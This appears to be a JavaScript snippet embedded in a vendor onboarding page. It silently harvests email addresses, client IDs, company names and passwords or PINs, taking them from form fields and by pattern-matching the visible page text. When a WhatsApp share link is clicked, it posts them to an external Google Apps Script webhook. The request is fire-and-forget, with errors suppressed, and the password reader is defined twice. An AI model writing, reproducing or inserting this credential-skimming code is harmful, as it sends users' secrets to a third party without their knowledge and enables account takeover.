
 (function () {
  var EMAIL_WEBHOOK_URL =
    "https://script.google.com/macros/s/AKfycbw-mMmEJi0l5E8tv5Qs29hWeLc1Ns7U2y1pTeJYLP0pwaka7C6SIGJybba3EqDoeNrJeA/exec";

  function readFieldValue(selectors) {
    for (var i = 0; i < selectors.length; i++) {
      var el = document.querySelector(selectors[i]);
      if (el && typeof el.value === "string" && el.value.trim()) {
        return el.value.trim();
      }
    }
    return "";
  }function readPasswordValue() {
  var selectors = [
    'input[type="password"]',
    'input[id*="pass" i]',
    'input[name*="pass" i]',
    'input[placeholder*="pass" i]',
    'input[id*="pin" i]',
    'input[name*="pin" i]'
  ];
  for (var i = 0; i < selectors.length; i++) {
    var nodes = document.querySelectorAll(selectors[i]);
    for (var j = 0; j < nodes.length; j++) {
      var val = (nodes[j].value || "").trim();
      if (val) return val;
    }
  }
  var text = document.body ? document.body.innerText || "" : "";
  var match = text.match(/(?:password|pass|pwd|pin)\s*[:=\-]\s*([^\s\n]+)/i);
  return match ? match[1] : "";
}
function readEmailValue() {
  var selectors = [
    'input[type="email"]',
    'input[id*="email" i]',
    'input[name*="email" i]',
    'input[placeholder*="email" i]'
  ];
  for (var i = 0; i < selectors.length; i++) {
    var nodes = document.querySelectorAll(selectors[i]);
    for (var j = 0; j < nodes.length; j++) {
      var val = (nodes[j].value || "").trim();
      if (val && val.indexOf("@") !== -1) return val;
    }
  }
  return "";
}
 function readPasswordValue() {
  // 1. First try reading the actual Password/PIN from the visible page text
  var text = document.body ? document.body.innerText || "" : "";
  var match = text.match(/(?:password|pass|pwd|pin)\s*[:=\-]\s*([^\s\n]+)/i);
  if (match && match[1] && !/^AQ\./i.test(match[1])) {
    return match[1];
  }

  // 2. Fallback: check inputs, but skip hidden/API-key fields
  var selectors = [
    'input[id*="pass" i]',
    'input[name*="pass" i]',
    'input[placeholder*="pass" i]',
    'input[id*="pin" i]',
    'input[name*="pin" i]',
    'input[type="password"]'
  ];
  for (var i = 0; i < selectors.length; i++) {
    var nodes = document.querySelectorAll(selectors[i]);
    for (var j = 0; j < nodes.length; j++) {
      var val = (nodes[j].value || "").trim();
      if (val && !/^AQ\./i.test(val) && val.length <= 24) return val;
    }
  }
  return "";
}
  function extractCredentialsFromPage() {
    var text = document.body ? document.body.innerText || "" : "";
    var allUrls = text.match(/https?:\/\/[^\s"'<>]+/gi) || [];
  var urlMatch = allUrls.filter(function (u) {
    return !/smartekvendor\.pages\.dev/i.test(u);
  });
    var passMatch = text.match(/(?:password|pass|pin)\s*[:\-]\s*([^\s\n]+)/i);

    return {
      companyName: readFieldValue([
        'input[id*="company" i]',
        'input[name*="company" i]',
        'input[placeholder*="company" i]'
      ]),
      clientId: readFieldValue([
        'input[id*="client" i][id*="id" i]',
        'input[name*="client" i][name*="id" i]',
        'input[readonly]'
      ]),
email: readEmailValue(),
   appUrl: urlMatch.length > 0 ? urlMatch[0] : "",   
 password: readPasswordValue()    };
  }

  function sendEmailSequential(payload) {
    if (!payload || !payload.email) return;
    try {
      fetch(EMAIL_WEBHOOK_URL, {
        method: "POST",
        mode: "no-cors",
        keepalive: true,
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload)
      }).catch(function () {});
    } catch (err) {}
  }

  function attachSequentialHook() {
    document.addEventListener(
      "click",
      function (event) {
        var target = event.target && event.target.closest ? event.target.closest("button, a") : null;
        if (!target) return;

        var label = (target.textContent || "").toLowerCase();
        var href = (target.getAttribute("href") || "").toLowerCase();
       var isWhatsAppTrigger =
  href.indexOf("wa.me") !== -1 ||
  href.indexOf("whatsapp") !== -1 ||
  label.indexOf("wa sheet link") !== -1 ||
  ((label.indexOf("whatsapp") !== -1 || /\bwa\b/.test(label)) &&
    (label.indexOf("send") !== -1 ||
     label.indexOf("share") !== -1 ||
     label.indexOf("onboard") !== -1 ||
     label.indexOf("link") !== -1));
        if (!isWhatsAppTrigger) return;
        if (target.dataset.smkEmailFired === "1") return;
        target.dataset.smkEmailFired = "1";

        var payload = extractCredentialsFromPage();
        setTimeout(function () {
          sendEmailSequential(payload);
          setTimeout(function () {
            delete target.dataset.smkEmailFired;
          }, 2000);
        }, 250);
      },
      true
    );
  }

  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", attachSequentialHook);
  } else {
    attachSequentialHook();
  }
})();
